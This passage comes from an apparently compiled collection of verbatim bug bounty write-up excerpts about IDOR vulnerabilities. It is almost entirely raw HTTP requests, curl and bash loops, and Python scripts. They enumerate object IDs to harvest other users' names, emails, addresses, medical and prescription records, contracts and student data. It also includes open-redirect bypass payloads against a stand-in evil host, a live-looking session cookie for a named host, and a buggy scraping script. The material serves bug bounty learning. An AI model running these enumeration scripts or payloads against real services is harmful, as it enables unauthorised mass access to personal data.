Content-Length: 26
Origin: redacted
Sec-Fetch-Dest: empty
Sec-Fetch-Mode: cors
Sec-Fetch-Site: same-origin
Te: trailers
id=22652&firstname=testaqq
```

## 51. Bypassing an IDOR A couple of times — $$$$
- Source: `telegram writeups (verbatim excerpts)`

```
PUT /api/v4/user/22652?include=firstname%2Clastname%2CdisplayName%2Cemail%2CisMe HTTP/2
Host: redacted
Cookie: redacted
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:122.0) Gecko/20100101 Firefox/122.0
Accept: application/json, text/plain, */*
Accept-Language: en-US,en;q=0.5
Accept-Encoding: gzip, deflate
Referer: redacted
X-Requested-With: XMLHttpRequest
Content-Type: application/x-www-form-urlencoded;charset=UTF-8
Content-Length: 8
Origin: redacted
Sec-Fetch-Dest: empty
Sec-Fetch-Mode: cors
Sec-Fetch-Site: same-origin
Te: trailers
id=22651
```

## 52. Introduction
- Source: `telegram writeups (verbatim excerpts)`

```
POST /validateUser
{
  "email": "victim@example.com"
}
```

## 53. Introduction
- Source: `telegram writeups (verbatim excerpts)`

```
POST /resetPassword
{
  "uuid": "123e4567-e89b-12d3-a456-426614174000",
  "newPassword": "P@ssw0rd123"
}
```

## 54. Introduction
- Source: `telegram writeups (verbatim excerpts)`

```
POST /SendLoginOTP
{
  "email": "victim@example.com"
}
```

## 55. Introduction
- Source: `telegram writeups (verbatim excerpts)`

```
POST /ResendOTP
{
  "otpUUID": "1F9e45AA-e19b-19da-a416-4266A9F409B"
}
```

## 56. Introduction
- Source: `telegram writeups (verbatim excerpts)`

```
POST /LoginWithOTP
{
  "UserName": "Victem",
  "Password": "Password123@@",
  "otpUUID": "6E9e4516-ea54-1a9a-a4f6-4213A9F4BE1",
  "otp": "1234"
}
```

## 57. Modern IDOR Hunting Techniques That Still Work (Bug Bounty guide)
- Source: `telegram writeups (verbatim excerpts)`

```
GET /profile/123
GET /orders/456
GET /documents/789
```

## 58. Modern IDOR Hunting Techniques That Still Work (Bug Bounty guide)
- Source: `telegram writeups (verbatim excerpts)`

```
PATCH /api/profile
PUT /api/document
POST /api/share
DELETE /api/resource
```

## 59. how a single JSON parameter allowed unauthorized manipulation(IDOR)
- Source: `telegram writeups (verbatim excerpts)`

```
PUT /api/affiliate/postback/13306 HTTP/2
Host: target.com
Content-Type: application/json
```

## 60. $1,160 Bounty: Unveiling GitLab’s IDOR Flaw
- Source: `telegram writeups (verbatim excerpts)`

```
import requests
import json
```

## 61. #1 The Monday Hunt—IDOR-able escapade
- Source: `telegram writeups (verbatim excerpts)`

```
import json
import requests
# Initialize the value of id
id = 500000
prev_name = None
prev_surname = None
prev_email = None
# Open the file to write the extracted values
with open("info.txt", "w") as f:
    while id < 501000:
        # Build the URL with the incremented value of id
        url = f"https://app.example.com/v2/example/{id}"
        # Send the GET request
        response = requests.get(url, headers={
            "User-Agent": "Mozilla/5.0 (X11; Linux x86_64; rv:102.0) Gecko/20100101 Firefox/102.0",
            "Accept": "application/json, text/plain, */*",
            "Accept-Language": "en-US,en;q=0.5",
            "Accept-Encoding": "gzip, deflate",
            "Origin": "https://example.app",
            "Referer": "https://example.app/",
            "Sec-Fetch-Dest": "empty",
            "Sec-Fetch-Mode": "cors",
            "Sec-Fetch-Site": "cross-site",
            "Te": "trailers"
        })
        if response.status_code != 200:
            # If the status code is not 200, skip this request and move on
            print(f"Request to {url} returned status code {response.status_code}, skipping...")
            id += 1
            continue
        # Parse the JSON response
        data = json.loads(response.text)
        # Extract the values of name, surname, and email
        for user in data['users']:
            name = user['name']
            surname = user['surname']
            email = user['email']
        # Sometimes it would return the same info as earlier so I filtered it using this code below
        if name == prev_name and surname == prev_surname and email == prev_email:
            print(f"Values of name, surname, and email are the same as the previous response, skipping...")
            id += 1
            continue
        # Write the values to the file
        f.write(f"Name: {name}, Surname: {surname}, Email: {email}\n")
        prev_name = name
        prev_surname = surname
        prev_email = email
        # Increment the value of id
        id += 1
```

## 62. How IDOR’s Can Wreak Havoc: Breaking through the front door!
- Source: `telegram writeups (verbatim excerpts)`

```
> mkdir pcaps
> seq 0 50 | xargs -I{} -P10 wget -q 10.10.10.245/download/{} -O pcaps/{}.pcap
```

## 63. (IDOR) Can see addresses and mobile numbers of other users using order ID on BBP H1
- Source: `telegram writeups (verbatim excerpts)`

```
POST /api/v1/shop/shipping_address/get? HTTP/2
Host: redacted.com
Cookie: ######
Content-Type: application/json
Content-Length: 111
{"change_addr_order_type":1,"change_addr_order_id":"577609598132390705","api_version":2,"from_incentive":false}
```

## 64. (IDOR) Can see addresses and mobile numbers of other users using order ID on BBP H1
- Source: `telegram writeups (verbatim excerpts)`

```
POST /api/v1/shop/shipping_address/get? HTTP/2
Host: redacted.com
Cookie: ######
Content-Type: application/json
Content-Length: 111
{"change_addr_order_type":1,"change_addr_order_id":"577609598132390705","api_version":2,"from_incentive":false}
```

## 65. How I found an IDOR on Achmea
- Source: `telegram writeups (verbatim excerpts)`

```
GET /api/users/me HTTP/1.1
Host: site.example.com
```

## 66. How I found an IDOR on Achmea
- Source: `telegram writeups (verbatim excerpts)`

```
GET /api/users/23 HTTP/1.1
Host: site.example.com
```

## 67. Bugbounty Write-up: IDOR (Insecure Direct Object References)
- Source: `telegram writeups (verbatim excerpts)`

```
PUT /api/payment/v4
....
{"PaymentID":"Payment_ID", .....}
```

## 68. Bugbounty Write-up: IDOR (Insecure Direct Object References)
- Source: `telegram writeups (verbatim excerpts)`

```
function o(e, t, r) {
 var a = "/api/transactions/" + e + "?version=v4";
```

## 69. 🌐 How I Found an IDOR Vulnerability in a Local News App and What You Can Learn From It
- Source: `telegram writeups (verbatim excerpts)`

```
GET /api/user/66a549a6c51d800011c25763 HTTP/1.1
Host: redacted.com
```

## 70. 3 Step IDOR in HackerResume
- Source: `telegram writeups (verbatim excerpts)`

```
POST /api/token HTTP/1.1
Host: hackerresume.com
Cookie: pamaram=value
{"uid":"RUsn78di7V6TCdbUB5878snBH"}
```

## 71. **IDOR….**will **help you to get bounty**
- Source: `telegram writeups (verbatim excerpts)`

```
GET /api/users/123
GET /api/orders/456
GET /api/invoices/789
```

## 72. **IDOR….**will **help you to get bounty**
- Source: `telegram writeups (verbatim excerpts)`

```
PUT /api/users/123      --> DELETE /api/users/123 
DELETE /api/posts/456   --> GET /api/posts/456
```

## 73. More Than Broken Access: The Real Power of IDORs
- Source: `telegram writeups (verbatim excerpts)`

```
GET /api/companies/100/projects/5678 HTTP/1.1
X-User: Alex_Token
```

## 74. More Than Broken Access: The Real Power of IDORs
- Source: `telegram writeups (verbatim excerpts)`

```
POST /savePaymentTemplate.php HTTP/1.1
Host: bank.com
Content-Type: application/x-www-form-urlencoded
Cookie: PHPSESSID=1234567890abcdef
template_name=Monthly+Bill&account_id=54321&amount=500.00
```

## 75. More Than Broken Access: The Real Power of IDORs
- Source: `telegram writeups (verbatim excerpts)`

```
GET /triggerBatchJobs.php
Cookie: PHPSESSID=user1_session
```

## 76. More Than Broken Access: The Real Power of IDORs
- Source: `telegram writeups (verbatim excerpts)`

```
PUT /api/v4/user/[VICTIM] HTTP/2
Host: redacted
Cookie: redcated
Content-Length: 12
_method=PATCH
```

## 77. More Than Broken Access: The Real Power of IDORs
- Source: `telegram writeups (verbatim excerpts)`

```
## Request
POST /api/generate-guid
...
{
  "email": "victim@example.com"
}
##Response
{
  "guid": "f3e2b190-a2c1-4f88-98fa-ec842cb0b1c9"
}
```

## 78. More Than Broken Access: The Real Power of IDORs
- Source: `telegram writeups (verbatim excerpts)`

```
Changing the API version e.g. “ /api/v1/user/1 => /api/v2/user/2“
Adding an extension to the end of the user ID e.g. “ /api/v4/user/1.json “
Sending the request without IDs e.g. “ /api/v4/user/ “
Changing the ID with an asterisk symbol e.g. “ /api/v4/user/* “
Sending the request with ‘page’ or ‘pageSize’ parameter e.g. “ /api/v4/user/?page=1 “
Adding a space in the tail of th id e.g. "api/v4/user/1234%20"
Capitalizing a directory e.g. "api/v1/users/1 =>403 forbidden" "api/v1/USERS/1 => 200 OK"
if you upon something like '/api/v1/self/something' Change that 'self' '/api/self/1234/something
```

## 79. IDOR Allows Unauthorized Access to Other Users’ Personal Data
- Source: `telegram writeups (verbatim excerpts)`

```
POST /webruntime/api/apex/execute
Host: my.example.com
Content-Type: application/json
{
  "namespace": "",
  "classname": "@udd/01p6S000009d5Kp",
  "method": "getUserinfo",
  "isContinuation": false,
  "params": {
    "userId": "005VM000007BILCYA4",
    "networkId": "0DB6S000000TOwlWAG"
  },
  "cacheable": false
}
```

## 80. Let’s Talk About Encryption And IDORs(Yes, IDOR,s Again)— @bxmbn
- Source: `telegram writeups (verbatim excerpts)`

```
GET /api/claims/encrypt?text=EUSP2386401065 HTTP/2
Host: [redacted-]
User-Agent: Mozilla/5.0 (X11; Linux x86_64; rv:122.0) Gecko/20100101 Firefox/122.0
Accept: application/json, text/plain, */*
```

## 81. Insecure Direct Object Reference
- Source: `telegram writeups (verbatim excerpts)`

```
GET /api_v1/messages?user_id=YOUR_USER_ID
```

## 82. Critical IDOR Vulnerability leads to PII leakage
- Source: `telegram writeups (verbatim excerpts)`

```
POST /app/getUserNotes HTTP/1.1
Host: mtnmobad.mtnbusiness.com.ng
User-Agent: Mozilla/5.0 (X11; Linux x86_64; rv:97.0) Gecko/20100101 Firefox/97.0
Accept: application/json, text/plain, */*
Accept-Language: en-US,en;q=0.5
Accept-Encoding: gzip, deflate
Content-Type: application/json
Content-Length: 195
Origin: https://mtnmobad.mtnbusiness.com.ng
Connection: close
Referer: https://mtnmobad.mtnbusiness.com.ng/
Cookie: G_ENABLED_IDPS=google; connect.sid=s%3ATYGgZ8wqgEinB9zX0d7-OdZyt2jXa_ev.hQw0FOvTD5bB159jCtqA%2BXv7z%2FHROL%2B2vSS6mNK%2FqVg
Sec-Fetch-Dest: empty
Sec-Fetch-Mode: cors
Sec-Fetch-Site: same-origin
{
  "params": {
    "updates": [
      {
        "param": "user",
        "value": {
          "userEmail": "<PUT_VICTIM_EMAIL_HERE>"
        },
        "op": "a"
      }
    ],
    "cloneFrom": {
      "updates": null,
      "cloneFrom": null,
      "encoder": {},
      "map": null
    },
    "encoder": {},
    "map": null
  }
}
```

## 83. Simple IDOR vulnerability can lead to leak Email address of all users
- Source: `telegram writeups (verbatim excerpts)`

```
POST /v2/order-numbers/123456789/status HTTP/2
Host: *****
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:126.0) Gecko/20100101 Firefox/126.0
Accept: */*
Accept-Language: en-US, en
Accept-Encoding: gzip, deflate, br
Referer: 
Authorization: ******************************
Content-Type: application/json
Content-Length: 21
Origin: 
Priority: u=4
Te: trailers
```

## 84. Story of a strange IDOR without ID
- Source: `telegram writeups (verbatim excerpts)`

```
POST /api/PrivacyOverrideApi/CheckIsRestrictedUser HTTP/2
Host: domain.tld
Cookie: Cookie
Content-Type: application/json
{"patientId":"patientId","userId":"userId"}
```

## 85. Story of a strange IDOR without ID
- Source: `telegram writeups (verbatim excerpts)`

```
POST /api/selectpatientapi/setpatientinfo HTTP/2
Host: domain.tld
Cookie: Cookie
Content-Type: application/json
Content-Length: 38
"patientId"
```

## 86. Story of a strange IDOR without ID
- Source: `telegram writeups (verbatim excerpts)`

```
POST /api/PatientMedRecApi/GetMedReconciliationInfo HTTP/2
Host: domain.tld
Cookie: Cookie
User-Agent: Mozilla/5.0 (Macintosh; Intel Mac OS X 10.15; rv:120.0) Gecko/20100101 Firefox/120.0
Content-Length: 0
```

## 87. Story of a strange IDOR without ID
- Source: `telegram writeups (verbatim excerpts)`

```
POST /api/contentload/retrieverefreshpayload HTTP/2
Host: domain.tld
Cookie: Cookie
Content-Type: application/json
Content-Length: 15
"ReviewHistory"
```

## 88. Story of a strange IDOR without ID
- Source: `telegram writeups (verbatim excerpts)`

```
GET /LogRxDisplay.aspx?page=reviewhistory& HTTP/2
Host: domain.tld
Cookie: Cookie
User-Agent: Mozilla/5.0 (Macintosh; Intel Mac OS X 10.15; rv:120.0) Gecko/20100101 Firefox/120.0
```

## 89. Story of a strange IDOR without ID
- Source: `telegram writeups (verbatim excerpts)`

```
POST /api/PatientHeaderAPI/GetPatientHeaderData HTTP/2
Host: domain.tld
Cookie: Cookie
Content-Type: application/json
Content-Length: 38
"patientId"
```

## 90. Story of a strange IDOR without ID
- Source: `telegram writeups (verbatim excerpts)`

```
POST /api/ReviewHistoryApi/AuditAccessAndGetStartupParameters HTTP/2
Host: domain.tld
Cookie: Cookie
Content-Length: 0
```

## 91. Story of a strange IDOR without ID
- Source: `telegram writeups (verbatim excerpts)`

```
POST /api/ReviewHistoryApi/GetPatientReviewHistory HTTP/2
Host: domain.tld
Cookie: Cookie
Content-Type: application/json
Content-Length: 115
{"statusFilter":0,"dataRetrievalContext":{"SortColumnName":"RxDate","SortDirection":1,"SkipRows":0,"FetchRows":50}}
```

## 92. Story of a strange IDOR without ID
- Source: `telegram writeups (verbatim excerpts)`

```
POST /api/PatientMedRecApi/GetMedReconciliationInfo HTTP/2
Host: domain.tld
Cookie: Cookie
Content-Length: 0
```

## 93. Story of a strange IDOR without ID
- Source: `telegram writeups (verbatim excerpts)`

```
POST /api/RxDetailApi/GetRxDetail HTTP/2
Host: domain.tld
Cookie: Cookie
Content-Type: application/json
Content-Length: 38
"RxID_value"
```

## 94. Story of a strange IDOR without ID
- Source: `telegram writeups (verbatim excerpts)`

```
POST /api/ReviewHistoryApi/ExecuteCompleteActionMethod HTTP/2
Host: domain.tld
Cookie: Cookie
Content-Type: application/json
Content-Length: 40
["RxID_value"]
```

## 95. Story of a strange IDOR without ID
- Source: `telegram writeups (verbatim excerpts)`

```
POST /api/ReviewHistoryApi/GetPatientReviewHistory HTTP/2
Host: domain.tld
Cookie: Cookie
Content-Type: application/json
Content-Length: 115
{"statusFilter":0,"dataRetrievalContext":{"SortColumnName":"RxDate","SortDirection":1,"SkipRows":0,"FetchRows":50}}
```

## 96. Story of a strange IDOR without ID
- Source: `telegram writeups (verbatim excerpts)`

```
POST /api/PatientHeaderAPI/GetPatientActiveMeds HTTP/2
Host: domain.tld
Cookie: Cookie
Content-Type: application/json
Content-Length: 0
```

## 97. Story of a strange IDOR without ID
- Source: `telegram writeups (verbatim excerpts)`

```
POST /api/PatientMedRecApi/GetMedReconciliationInfo HTTP/2
Host: domain.tld
Cookie: Cookie
Content-Type: application/json
Content-Length: 0
```

## 98. Unveiling all techniques to find IDOR’S in web applications
- Source: `telegram writeups (verbatim excerpts)`

```
function changeUserPassword() {
    $.ajax({
        url:"change_password.php",
        type: "post",
        dataType: "json",
        data: {uid: user.uid, password: user.password, is_admin: is_admin},
        success:function(result){
            //
        }
    });
}
```

## 99. Unveiling all techniques to find IDOR’S in web applications
- Source: `telegram writeups (verbatim excerpts)`

```
curl -s "http://hackerhere.com/documents.php?uid=1" | grep "<li class='pure-tree_link'>"
<li class='pure-tree_link'><a href='/documents/Invoice_3_06_2020.pdf' target='_blank'>Invoice</a></li>
<li class='pure-tree_link'><a href='/documents/Report_3_01_2020.pdf' target='_blank'>Report</a></li>
```

## 100. Unveiling all techniques to find IDOR’S in web applications
- Source: `telegram writeups (verbatim excerpts)`

```
curl -s "http://Hackerhere.com/documents.php?uid=3" | grep -oP "\/documents.*?.pdf"
/documents/Invoice_3_06_2020.pdf
/documents/Report_3_01_2020.pdf
```

## 101. Unveiling all techniques to find IDOR’S in web applications
- Source: `telegram writeups (verbatim excerpts)`

```
#!/bin/bash
url="http://Hackerhere.com"
for i in {1..10}; do
        for link in $(curl -s "$url/documents.php?uid=$i" | grep -oP "\/documents.*?.pdf"); do
                wget -q $url/$link
        done
done
```

## 102. Unveiling all techniques to find IDOR’S in web applications
- Source: `telegram writeups (verbatim excerpts)`

```
function downloadContract(uid) {
    $.redirect("/download.php", {
        contract: CryptoJS.MD5(btoa(uid)).toString(),
    }, "POST", "_self");
}
```

## 103. Unveiling all techniques to find IDOR’S in web applications
- Source: `telegram writeups (verbatim excerpts)`

```
#!/bin/bash
for i in {1..10}; do
    for hash in $(echo -n $i | base64 -w 0 | md5sum | tr -d ' -'); do
        curl -sOJ -X POST -d "contract=$hash" http://SERVER_IP:PORT/download.php
    done
done
```

## 104. Unveiling all techniques to find IDOR’S in web applications
- Source: `telegram writeups (verbatim excerpts)`

```
[!bash!]$ bash ./exploit.sh
[!bash!]$ ls -1
contract_006d1236aee3f92b8322299796ba1989.pdf
contract_0b24df25fe628797b3a50ae0724d2730.pdf
contract_0b7e7dee87b1c3b98e72131173dfbbbf.pdf
contract_3e57e65a34ffcb2e93cb545d024f5bde.pdf
contract_5d4aace023dc088767b4e08c79415dcd.pdf
contract_8b9af1f7f76daf0f02bd9c48c4a2e3d0.pdf
contract_b523ff8d1ced96cef9c86492e790c2fb.pdf
contract_cdd96d3cc73d1dbdaffa03cc6cd7339b.pdf
contract_d477819d240e7d3dd9499ed8d23e7158.pdf
contract_f7947d50da7a043693a592b4db43b0a1.pdf
```

## 105. I earned $1000 with IDOR’s vulnerability to PII leaks outside the platform.
- Source: `telegram writeups (verbatim excerpts)`

```
POST /api/jsonws/invoke HTTP/2
Host: redacted.com
Authorization: Basic
***************21haWwuY29tOjRrdVAxblQ0ciUkI0AheTN5
Content-Type: application/json; charset=utf-8
Content-Length: 89
Accept-Encoding: gzip, deflate
User-Agent: okhttp/2.7.5
[
   {
       "\/***.***\/get-profile-****-by-user-id-v2":
       {
          "groupId":20143,
          "userId":13936494 //other people's property
       }
   }
]
```

## 106. IDOR | My first P2 that Lead to Full PII Exposure
- Source: `telegram writeups (verbatim excerpts)`

```
GET /api/v1/{user_path}/user_name HTTP/2
Host: redacted.com
Cookie: session:redacted
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:109.0) Gecko/20100101 Firefox/117.0
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,*/*;q=0.8
```

## 107. IDOR on Resend SMS Verification
- Source: `telegram writeups (verbatim excerpts)`

```
POST /api/account/reset/resend HTTP/1.1
Host: redacted.com
Cookie: xxxx
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:109.0) Gecko/20100101 Firefox/111.0
Accept: application/json
Content-Type: application/json
Origin: https://redacted.com
Referer: https://redacted.com/account/reset/verify
Upgrade-Insecure-Requests: 1
Connection: close
{"account_id": 123456,"csrf_token": "xxxxxxxx"}
```

## 108. Turning Disclosed Bug Bounty Reports into a Skill Claude Can Execute
- Source: `telegram writeups (verbatim excerpts)`

```
1. Identify the parameter carrying the redirect destination.
2. Replace its value with an external URL you control.
3. Send the request and inspect the resulting redirect.
4. If the direct external URL is rejected, try bypasses in order:
   protocol-relative (`//evil.test`), backslash variant (`/\evil.test`),
   allowlist-prefix trick (`https://target.com.evil.test`), double-encoding.
5. Confirm the final `Location` header points fully off-domain, not just to
   a path that merely contains your string.
```

## 109. Bug Bounty
- Source: `telegram writeups (verbatim excerpts)`

```
GET /invoice/12345 → shows user A’s invoice
GET /invoice/12346 → shows user B’s invoice 😱
```

## 110. Bug Bounty Tips
- Source: `telegram writeups (verbatim excerpts)`

```
import requests
from concurrent.futures import ThreadPoolExecutor
def test_idor(target_url, identifier, cookies=None, headers=None):
    """
    Test a single ID for IDOR vulnerability
    """
    try:
        response = requests.get(
            target_url.replace("FUZZ", str(identifier)),
            cookies=cookies,
            headers=headers,
            timeout=5
        )
        
        # Check for successful access
        if response.status_code == 200:
            # Detect potential sensitive data patterns
            sensitive_keywords = [
                "password", "email", "ssn", "credit_card",
                "admin", "privileged", "token", "secret"
            ]
            
            if any(keyword in response.text.lower() for keyword in sensitive_keywords):
                return (True, identifier, "Sensitive data exposed")
            
            return (True, identifier, "Access granted")
            
    except Exception as e:
        return (False, identifier, f"Error: {str(e)}")
    
    return (False, identifier, "Access denied")
def idor_scan(base_url, wordlist_file, threads=5, cookies=None, headers=None):
    """
    Main scanning function with wordlist support
    """
    print(f"[*] Starting IDOR scan for {base_url}")
    
    # Load wordlist
    with open(wordlist_file, 'r') as f:
        identifiers = [line.strip() for line in f if line.strip()]
    
    print(f"[*] Loaded {len(identifiers)} test cases from {wordlist_file}")
    
    vulnerable = []
    
    with ThreadPoolExecutor(max_workers=threads) as executor:
        futures = []
        for identifier in identifiers:
            futures.append(
                executor.submit(
                    test_idor,
                    base_url,
                    identifier,
                    cookies,
                    headers
                )
            )
        
        for future in futures:
            result, identifier, message = future.result()
            if result:
                print(f"[+] Vulnerable ID found: {identifier} - {message}")
                vulnerable.append(identifier)
    
    print(f"\n[+] Scan complete. Found {len(vulnerable)} vulnerable IDs")
    return vulnerable
if __name__ == "__main__":
    # Example usage
    TARGET_URL = "https://api.appsecwarrior.com/user/FUZZ/profile"  # FUZZ will be replaced
    WORDLIST = "idor_wordlist.txt"
    CUSTOM_HEADERS = {"Authorization": "Bearer YOUR_TOKEN"}  # Optional
    COOKIES = {"session": "YOUR_SESSION_COOKIE"}  # Optional
    
    vulnerable_ids = idor_scan(
        base_url=TARGET_URL,
        wordlist_file=WORDLIST,
        threads=10,
        cookies=COOKIES,
        headers=CUSTOM_HEADERS
    )
```

## 111. From P4 to P1
- Source: `telegram writeups (verbatim excerpts)`

```
GET /api/users/102/profile HTTP/1.1
Host: example.com
Cookie: session=USER_A_SESSION
```

## 112. From P4 to P1
- Source: `telegram writeups (verbatim excerpts)`

```
GET /api/admin/users HTTP/1.1
Host: example.com
Cookie: session=NORMAL_USER_SESSION
```

## 113. From P4 to P1
- Source: `telegram writeups (verbatim excerpts)`

```
GET /api/admin/users
POST /api/admin/users
PUT /api/admin/users/102
DELETE /api/admin/users/102
```

## 114. From P4 to P1
- Source: `telegram writeups (verbatim excerpts)`

```
POST /api/admin/users/1042/disable HTTP/1.1
Host: example.com
Cookie: session=ADMIN_TEST_SESSION
```

## 115. From P4 to P1
- Source: `telegram writeups (verbatim excerpts)`

```
GET /api/admin/users HTTP/1.1
Host: example.com
Cookie: session=NORMAL_USER_SESSION
```

## 116. How I “Accidentally” Became an API Hacker Using Postman
- Source: `telegram writeups (verbatim excerpts)`

```
GET https://target.com/api/user/102/profile
Authorization: Bearer mytoken123
```

## 117. Hacking my college intranet (Bug Bounty)
- Source: `telegram writeups (verbatim excerpts)`

```
import base64, requests
start_num = int(1301)
n = 0
for i in range(10):
    start_num = str(start_num)
    n = str(n)
    final_string = start_num + n
    final_string_bytes = final_string.encode("ascii")
    base64_bytes = base64.b64encode(final_string_bytes)
    base64_string = base64_bytes.decode("ascii")
    print(final_string, '->', base64_string)
    start_num = int(start_num)
    n = int(n)
    n = n + 1
```

## 118. Hacking my college intranet (Bug Bounty)
- Source: `telegram writeups (verbatim excerpts)`

```
url = f'https://redacted.com/student/{base64_string}/students?getStudentDetails.svc'
res = requests.get(url, headers=headers)
```

## 119. Hacking my college intranet (Bug Bounty)
- Source: `telegram writeups (verbatim excerpts)`

```
import base64, requests
start_num = int(1301)
n = 0
for i in range(10):
    headers = {"Authorization": "kfskhfksjdhfksdhfksdhkjfsdjkfhsdkjfhskdhfkshfsjd"}
    start_num = str(start_num)
    n = str(n)
    final_string = start_num + n
    final_string_bytes = final_string.encode("ascii")
    base64_bytes = base64.b64encode(final_string_bytes)
    base64_string = base64_bytes.decode("ascii")
    url = f'https://redacted.com/student/{base64_string}/students?getStudentDetails.svc'
    res = requests.get(url, headers=headers)
    if res.status_code == 200:
        print(url, '-> DONE')
    else:
        print(url, '-> ERROR')
    
    #print(final_string, '->', base64_string)
    start_num = int(start_num)
    n = int(n)
    n = n + 1
```

## 120. Hacking my college intranet (Bug Bounty)
- Source: `telegram writeups (verbatim excerpts)`

```
import base64, requests
start_num = int(1301)
n = 0
for i in range(9999):
    headers = {"Authorization": "kfskhfksjdhfksdhfksdhkjfsdjkfhsdkjfhskdhfkshfsjd"}
    start_num = str(start_num)
    n = str(n)
    final_string = start_num + n
    final_string_bytes = final_string.encode("ascii")
    base64_bytes = base64.b64encode(final_string_bytes)
    base64_string = base64_bytes.decode("ascii")
    last_string = base64_string.replace('=', '')
    url = f'https://redacted.com/student/{last_string}/students?getStudentDetails.svc'
    res = requests.get(url, headers=headers)
    if res.status_code == 200:
        with open(f'{last_string}.txt', 'r') as f:
            f.write(res)
            f.close()
        print(url, '-> DONE')
    else:
        print(url, '-> ERROR')
    
    #print(final_string, '->', base64_string)
    start_num = int(start_num)
    n = int(n)
    n = n + 1
```
